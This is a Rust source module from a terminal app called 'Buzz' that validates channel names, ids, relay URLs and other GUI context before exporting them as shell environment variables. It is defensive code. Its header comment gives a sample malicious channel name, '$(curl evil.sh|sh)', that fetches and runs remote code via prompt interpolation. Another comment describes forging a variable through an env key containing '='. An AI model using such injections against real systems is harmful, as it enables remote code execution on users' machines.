//! GUI context injected into the child shell.
//!
//! The terminal knows which channel and thread the user is looking at, so a
//! script in the substrate can act on it. That context crosses a trust
//! boundary: a channel *name* is attacker-controlled — anyone who can create
//! a channel picks the string — and it lands in an environment variable that
//! shells interpolate into prompts. A `PS1` containing `$BUZZ_CHANNEL` turns a
//! channel named `$(curl evil.sh|sh)` into command execution the moment the
//! user opens a terminal.
//!
//! Two rules follow, and the second one is the load-bearing one:
//!
//! 1. **Validate, don't sanitize.** Stripping dangerous characters is an
//!    endless negotiation with an attacker who chooses the input. We accept a
//!    conservative character class and reject everything else.
//! 2. **On rejection, substitute — never strip.** A stripped name is still a
//!    name, and it is *wrong* in a way the user cannot see: `$(evil)` becomes
//!    `evil`, which looks like a real channel. We substitute the channel UUID,
//!    which is unambiguous, always safe, and visibly not a name — the user can
//!    tell something was replaced.
//!
//! The name is not the only attacker-controlled field. The channel id and
//! thread id come from the route, which a `buzz://message` link sets, and the
//! relay URL is whatever the community was joined with. Each is accepted only
//! in the format Buzz issues (UUID, event id, shell-inert websocket URL); on
//! rejection the substitute is the fixed [`REJECTED_VALUE`], never another
//! caller-supplied field.

/// Maximum accepted channel-name length, in characters.
const MAX_CHANNEL_NAME_CHARS: usize = 64;

/// The GUI state a spawned terminal is told about.
#[derive(Debug, Clone)]
pub struct GuiContext {
    pub channel_id: String,
    pub channel_name: String,
    pub thread_id: Option<String>,
    pub npub: String,
    pub relay_url: String,
    pub session_id: String,
}

/// Returns true if `name` is safe to expose as `BUZZ_CHANNEL`.
///
/// Unicode letters, digits and marks are accepted so non-Latin channel names
/// survive, plus space and `-`/`_`/`.`. Everything a shell gives meaning to —
/// `$`, backtick, `;`, `|`, `&`, quotes, newline, NUL, `=` — is outside the
/// class and therefore rejected rather than removed.
fn is_safe_channel_name(name: &str) -> bool {
    !name.is_empty()
        && name.chars().count() <= MAX_CHANNEL_NAME_CHARS
        && name
            .chars()
            .all(|c| c.is_alphanumeric() || matches!(c, ' ' | '-' | '_' | '.'))
}

/// Substituted for any context value that fails validation. A fixed literal,
/// never another caller-supplied field: every field here can come from a
/// route or a message link, so falling back from one to another only moves
/// the attacker's string.
pub const REJECTED_VALUE: &str = "invalid";

/// Maximum accepted relay URL length, in bytes.
const MAX_RELAY_URL_LEN: usize = 512;

/// Maximum accepted npub length, in bytes.
const MAX_NPUB_LEN: usize = 128;

/// Maximum accepted session id length, in bytes.
const MAX_SESSION_ID_LEN: usize = 64;

/// Returns true if `id` is a hyphenated UUID, the channel id format the relay
/// issues (`h` tags are parsed as UUIDs).
fn is_channel_uuid(id: &str) -> bool {
    let bytes = id.as_bytes();
    bytes.len() == 36
        && bytes.iter().enumerate().all(|(i, &b)| match i {
            8 | 13 | 18 | 23 => b == b'-',
            _ => b.is_ascii_hexdigit(),
        })
}

/// Returns true if `id` is a Nostr event id: 64 hex characters.
fn is_event_id(id: &str) -> bool {
    id.len() == 64 && id.bytes().all(|b| b.is_ascii_hexdigit())
}

/// Returns true if `url` is a `ws://` or `wss://` URL made only of characters
/// no shell gives meaning to. Userinfo, queries, fragments and bracketed
/// hosts are rejected along with every quoting, expansion and glob character.
fn is_safe_relay_url(url: &str) -> bool {
    let rest = url
        .strip_prefix("wss://")
        .or_else(|| url.strip_prefix("ws://"));
    let Some(rest) = rest else {
        return false;
    };
    let host = rest.split('/').next().unwrap_or_default();
    url.len() <= MAX_RELAY_URL_LEN
        && !host.is_empty()
        && !host.starts_with(':')
        && rest.bytes().all(|b| {
            b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_' | b'~' | b':' | b'/' | b'%')
        })
}

/// Returns true if `npub` is shaped like a bech32 `npub1…` key.
fn is_safe_npub(npub: &str) -> bool {
    npub.len() <= MAX_NPUB_LEN
        && npub.strip_prefix("npub1").is_some_and(|data| {
            !data.is_empty()
                && data
                    .bytes()
                    .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
        })
}

/// Returns true if `id` is a plain alphanumeric-and-hyphen session id.
fn is_safe_session_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= MAX_SESSION_ID_LEN
        && id.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
}

/// The value to expose as `BUZZ_CHANNEL_ID`: the channel UUID when it is one,
/// otherwise [`REJECTED_VALUE`].
pub fn channel_id_display(context: &GuiContext) -> &str {
    if is_channel_uuid(&context.channel_id) {
        &context.channel_id
    } else {
        REJECTED_VALUE
    }
}

/// The value to expose as `BUZZ_CHANNEL`: the name when it is safe, otherwise
/// the channel UUID, otherwise [`REJECTED_VALUE`].
pub fn channel_display(context: &GuiContext) -> &str {
    if is_safe_channel_name(&context.channel_name) {
        &context.channel_name
    } else {
        channel_id_display(context)
    }
}

/// The value to expose as `BUZZ_THREAD_ID`, or `None` when there is no thread
/// or the thread id is not an event id.
pub fn thread_id_display(context: &GuiContext) -> Option<&str> {
    context
        .thread_id
        .as_deref()
        .filter(|thread_id| is_event_id(thread_id))
}

/// The value to expose as `BUZZ_RELAY_URL`: the URL when it is a shell-inert
/// websocket URL, otherwise [`REJECTED_VALUE`].
pub fn relay_url_display(context: &GuiContext) -> &str {
    if is_safe_relay_url(&context.relay_url) {
        &context.relay_url
    } else {
        REJECTED_VALUE
    }
}

/// Returns true if `key` is a well-formed POSIX env var name:
/// `[A-Za-z_][A-Za-z0-9_]*`.
///
/// Mirrors `is_well_formed_env_key` in the desktop crate
/// (`src/managed_agents/env_vars.rs`), whose rationale applies verbatim here:
/// `CommandBuilder::env` will pass a key containing `=` straight into the
/// child's environ block, where `getenv("FOO")` matches whatever follows the
/// first `=`. A key `BUZZ_CHANNEL=x` with value `y` lands as
/// `BUZZ_CHANNEL=x=y`, so `getenv("BUZZ_CHANNEL")` returns `"x=y"` — a way to
/// forge a variable the fence otherwise controls.
///
/// Every key we inject is a compile-time literal today, so this cannot fire
/// yet. It is here because the *next* injected key may not be: the check
/// belongs at the boundary, not in the reviewer's memory.
pub fn is_well_formed_env_key(key: &str) -> bool {
    let mut chars = key.chars();
    match chars.next() {
        Some(c) if c == '_' || c.is_ascii_alphabetic() => {}
        _ => return false,
    }
    chars.all(|c| c == '_' || c.is_ascii_alphanumeric())
}

/// The context variables to inject, in order.
///
/// Every value is validated against the format Buzz itself issues; anything
/// else becomes [`REJECTED_VALUE`]. `BUZZ_CHANNEL` carries the validated
/// display value; `BUZZ_CHANNEL_ID` is only ever a UUID, so a script that
/// needs an unambiguous identifier has one that no channel name can spoof.
pub fn context_vars(context: &GuiContext) -> Vec<(&'static str, String)> {
    let npub = if is_safe_npub(&context.npub) {
        context.npub.as_str()
    } else {
        REJECTED_VALUE
    };
    let session_id = if is_safe_session_id(&context.session_id) {
        context.session_id.as_str()
    } else {
        REJECTED_VALUE
    };
    let mut vars = vec![
        ("BUZZ_CHANNEL_ID", channel_id_display(context).to_owned()),
        ("BUZZ_CHANNEL", channel_display(context).to_owned()),
        ("BUZZ_NPUB", npub.to_owned()),
        ("BUZZ_RELAY_URL", relay_url_display(context).to_owned()),
        ("BUZZ_TERM_SESSION", session_id.to_owned()),
        ("BUZZ_TERM_VERSION", env!("CARGO_PKG_VERSION").to_owned()),
    ];
    // Absent rather than empty when the user is not in a thread: `-n
    // "$BUZZ_THREAD_ID"` and `${BUZZ_THREAD_ID+set}` should agree. A thread id
    // that is not an event id is treated as no thread.
    if let Some(thread_id) = thread_id_display(context) {
        vars.push(("BUZZ_THREAD_ID", thread_id.to_owned()));
    }
    vars
}
